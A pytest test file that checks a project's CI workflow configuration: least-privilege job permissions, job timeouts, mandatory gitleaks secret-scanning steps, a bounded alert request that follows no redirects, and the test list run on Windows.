def test_only_the_recording_job_may_write_to_the_repository() -> None:
    """It never runs on a pull request, which could be of a fork."""
    text = _read("ci.yml")

    assert "\npermissions:\n  contents: read\n" in text
    assert [
        job
        for job, body in _jobs(text).items()
        if re.search(r": write(-all)?$", body, re.MULTILINE)
    ] == ["record"]


@pytest.mark.parametrize("job", ["check", "windows"])
def test_a_job_that_runs_the_suite_is_bounded_in_time(job: str) -> None:
    text = _jobs(_read("ci.yml"))[job]

    assert re.search(r"^    timeout-minutes: \d+$", text, re.MULTILINE)


def test_the_alert_job_holds_no_permission_and_can_fail() -> None:
    job = _jobs(_read("security.yml"))["notify"]

    assert "    permissions: {}\n" in job
    assert job.count("permissions") == 1
    assert "continue-on-error" not in job


@pytest.mark.parametrize(
    "step_name", ["Install gitleaks", "Show that the gitleaks tests ran"]
)
def test_the_gitleaks_steps_of_ci_cannot_be_switched_off(
    step_name: str,
) -> None:
    check = _jobs(_read("ci.yml"))["check"]
    step = check.split(f"- name: {step_name}\n", 1)[1]
    step = step.split("      - name:", 1)[0]

    # Off in the jobs that play the tests, and on wherever the gates run.
    assert re.findall(r"^        (?:if|continue-on-error):.*$", step, re.M) == [
        "        if: ${{ matrix.part == 'gates' }}"
    ]


def test_the_alert_request_is_bounded_and_follows_no_redirect(
    tmp_path: Path,
) -> None:
    _send_alert(tmp_path, ALERT_URL)
    argv = (tmp_path / "argv").read_text().splitlines()

    assert "--globoff" in argv
    assert argv[argv.index("--max-time") + 1].isdigit()
    assert not any(a == "-L" or a.startswith("--location") for a in argv)


def test_the_windows_job_runs_the_tests_it_lists(tmp_path: Path) -> None:
    job = _jobs(_read("ci.yml"))["windows"]
    script = _run_script(job, "Run the tests listed for Windows")
    _fake(tmp_path, "poetry", 'printf "%s\\n" "$@" > "$FOLDER/argv"')

    result = _run(
        script, PATH=f"{tmp_path}:/usr/bin:/bin", FOLDER=str(tmp_path)
    )

    assert result.returncode == 0, result.stderr
    argv = (tmp_path / "argv").read_text().splitlines()
    assert argv[:2] == ["run", "pytest"]
    assert (
        "tests/test_init_cli.py::test_force_overwrites_an_existing_file" in argv
    )
